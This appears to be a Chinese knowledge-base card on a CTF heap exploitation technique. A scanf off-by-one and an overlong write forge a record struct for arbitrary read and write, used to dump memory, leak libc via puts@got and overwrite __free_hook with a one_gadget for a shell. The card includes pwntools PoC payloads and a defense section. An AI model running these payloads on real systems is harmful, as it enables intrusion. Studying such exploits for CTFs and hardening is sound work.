---
id: binary-pwn-heap-blind-offbyone-forged-record-arbitrary-rw-dump
title: 盲打堆区 off-by-one：scanf 尾部 NUL 与超长写入伪造记录结构，取得任意读写 dump 内存后覆写 free_hook
type: scenario
domain: binary
path: binary/pwn/heap
technique: blind-heap-offbyone-forged-record-arbitrary-rw-dump
tags:
- pwn
- heap
- blind
- off-by-one
- scanf
- arbitrary-read
- arbitrary-write
- dump
- got
- free-hook
- one-gadget
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1234
  verified_at: '2026-12-14T08:47:28+08:00'
  notes: 已对照原文全文核对：scanf 尾部 NUL 与超长写、伪造记录 12 地址 12 地址 布局、puts GOT 泄 libc、free_hook 写 one_gadget 与原文脚本一致；原文图片为外链图床未随文落盘无法核对；伪造记录与 NUL 对齐精确布局原文未展开，卡内已按脚本推断并标注；正文敏感字样已清理；无其他未验证点
url: /docs/binary/pwn/heap/binary-pwn-heap-blind-offbyone-forged-record-arbitrary-rw-dump/
draft: false
kb_aliases:
- 盲打堆
- blind heap pwn
- 堆区盲打
- scanf NUL 单字节溢出
- 伪造结构体任意读
- 堆 dump 内存
- 盲打 offbyone
---

## 一句话结论

在拿不到二进制的菜单堆题盲打中，`scanf("%s")` 会在输入末尾追加 `\x00`（单字节溢出）且不受提示长度限制（可超长写满相邻块），利用这两点把相邻的“记录”结构伪造成 `{size=12, ptr=目标地址, size=12, ptr=目标地址}`；此后 display 按记录指针打印、change 按记录指针写回，分别变成任意读与任意写，可逐地址 dump 内存、找 puts@got 泄 libc，最后把 `__free_hook` 写成 one_gadget 并 free 触发拿 shell。

## 原理

- **scanf("%s") 的两个可利用特性**：一是读入完成后自动在缓冲区末尾写 `\x00`，当缓冲区正好填满时就是一个单字节溢出，可改写相邻字段的最低字节（如把大小 0x1068 截成 0x1000）；二是实际读入长度只受空白符限制，程序提示的 1~32 之类的长度上限若只在界面上声明、未在读取时限制，就可超长写入，溢出到相邻堆块。
- **盲测识别 scanf**：无二进制时通过输入特殊符号观察行为（直接中断、不回显等）区分 scanf/read/gets，确定是 scanf 才能预期尾部 NUL 与空白符截断行为。
- **记录结构即读写原语**：程序用结构体记录书本/条目（原文注释：`int name_size; char *name; int des_size; char *descript;`），菜单的 display 按记录中的指针打印内容，change 按记录中的指针写回内容。记录本身可被堆溢出覆盖时，攻击者填入自己的指针，display 就变成“读任意地址”、change 变成“写任意地址”。
- **伪造布局**：申请大块描述缓冲（原文 4200 字节），通过 change 写入 `0x1000-0x10` 字节填充（减去的 0x10 是一个 chunk 头 prev_size+size 的大小）后紧跟 4 个 qword：`12, addr, 12, addr`，把相邻记录覆盖成 name_size=12、name=addr、des_size=12、des=addr；随后再做一次 32 字节的改名输入，其尾部 NUL 改写相邻字段的最低字节，用于让伪造记录/大小落在预期位置（原文未展开说明该 NUL 的具体作用，按脚本推断）。
- **dump 内存**：display(0) 打印 name（即 addr 处内容），从 0x400000 起逐地址读取；读到空串说明该地址字节为 0，地址 +1 并在文件里补 `\x00`，直到覆盖代码段。dump 出的文件没有 SHT（dump 以 EOF 判断结尾，SHT 指向的文件偏移不会被载入内存），但仍可在 IDA 中按 32/64 位手工加载分析，找 GOT/PLT 与函数特征。
- **泄露 libc 与 getshell**：在 dump 中找到 puts@got；把伪造记录的 name 指针改成 puts_got，display 读出 puts 真实地址，用 LibcSearcher 等匹配 libc 版本；再把记录指针改成 `__free_hook`，用 change 写入 one_gadget（或 system），free 对应块触发。原文先用 system 替换 one_gadget，靠报错里出现 `sh` 确认 libc 版本，再换用满足约束的 one_gadget（`0x4526a`，约束 `[rsp+0x30]==NULL`，libc 2.23）。
- **地址稳定性**：先测试地址随机化；原文环境无 ASLR，堆与程序地址固定，dump 与伪造偏移都可复现。若 ASLR 开启，需先用泄露的堆地址推算程序基址，或用 mmap 申请大块内存降低随机化影响。

## 触发条件

- 无二进制/源码，只能通过菜单交互。
- 程序用 scanf（或同样“追加 NUL + 不限长”的函数）读取字符串，存在单字节溢出与可控长度超长写入。
- 堆上存在含指针的记录结构，且 display/change 直接使用记录中的指针。
- 地址稳定（无 ASLR，或可先泄露基址），否则 dump 与伪造偏移不可复现。

## 利用步骤

1. 测试菜单功能与输入行为，确认读取函数是 scanf（尾部 NUL、空白符截断），并确定记录结构字段布局。
2. 申请大块描述缓冲（原文 name 4200），用 change 写入 `(0x1000-0x10)*填充 + p64(12)+p64(addr)+p64(12)+p64(addr)`，伪造相邻记录；再做一次 32 字节改名输入，用其尾部 NUL 对齐字段。
3. display(0) 读取 addr 处内容；从 0x400000 起逐地址 dump（空串则 +1 补 `\x00`），直到覆盖代码段，离线分析找 puts@got/puts@plt。
4. 把伪造记录的 name 指针改成 puts_got、des 指针保留，display 泄露 puts 真实地址，匹配 libc 版本。
5. 再把记录指针改成 `__free_hook`，用 change 写入 one_gadget（约束不满足时先用 system 验证），free 对应块触发 shell。
6. 若 ASLR 开启，先泄露堆/程序基址再计算伪造偏移。

## PoC

伪造记录实现任意读（写入大块描述缓冲，原文 dump 阶段）：

```python
from pwn import *
# 记录结构：int name_size; char *name; int des_size; char *des;
# 伪造相邻记录为 name_size=12, name=addr, des_size=12, des=addr
ljust_offset = 0x1000 - 0x10          # 跳过一个 chunk 头
payload_des_dump = b'c' * ljust_offset + p64(12) + p64(addr) + p64(12) + p64(addr)
change(0, b"spring", payload_des_dump)
namechange(b"a" * 32)                 # 尾部 NUL 调整相邻字段最低字节
info = displayall_getdump(0)          # display 打印 addr 处内容，用于 dump
```

泄露 puts 并把 free_hook 写成 one_gadget（原文最终 exp 的核心步骤）：

```python
payload_got_get = b'c' * ljust_offset + p64(20) + p64(puts_got) + p64(20) + p64(first_heap_addr + 0x78)
change(0, b"spring", payload_got_get)
namechange(b"a" * 32)
puts_addr = displayall_getdump()      # 读 puts@got
libc = LibcSearcher('puts', puts_addr)
libc_base = puts_addr - libc.dump('puts')
freehook = libc_base + libc.dump('__free_hook')
one_gadget = libc_base + 0x4526a      # libc 2.23 约束 [rsp+0x30]==NULL
change(0, p64(puts_addr), p64(freehook))
change(1, p64(one_gadget), p64(libc_base + libc.dump('system')))
make_empty(1)                         # free 触发 __free_hook
io.interactive()
```

说明：原文脚本为 Python2，偏移（0x1000、0x78、0x4526a）与结构布局依赖具体题目，未在本机复跑；伪造记录与 NUL 对齐的精确堆布局原文未完整展开，需按目标调试调整。

## 变体与关联

- 非盲的 off-by-one 堆题通常有 show 直接泄露堆/代码/libc 指针，走 tcache/unsorted 叠块路线，见 [[binary-pwn-heap-offbyone-show-codebase-stdout-leak-freehook-mprotect-orw]]；本卡的区别是无任何泄露接口，必须先用伪造记录造出任意读。
- 盲打格式化字符串的 dump 路线见 [[ctf-pwn-blind-format-string-dump-binary-got-hijack]]（不同漏洞面，同样以 dump 二进制为第一阶段）。
- 栈上盲打（BROP）见 [[binary-pwn-rop-brop-blind-stop-gadget-plt-dump-libc]]；本卡是堆区盲打的对应物。
- 拿到 libc 后覆写 `__free_hook`/`__malloc_hook` 的通用套路见库内 free_hook/one_gadget 相关卡。
- 边界：scanf 被替换为限宽读取（`%31s`/fgets）、记录指针不可覆盖、地址随机化无法泄露、记录结构与推测不符时失效。

## 检测与防御

- 修复：字符串读取使用限宽（`%31s`、fgets）并校验长度；不在可溢出的相邻内存存放含指针的结构体；分配后按实际大小读写。
- 加固：Canary、PIE、ASLR、Full RELRO；`__free_hook` 在 glibc 2.34+ 已移除，旧版本可改用其他 hook/IO 链，但加固版本应保持 hook 不可写。
- 检测（审计）：输入中出现远超提示长度的字符串；菜单记录指针被改成非堆地址；程序异常大量打印任意地址内容；进程对 GOT/hook 区的写操作。
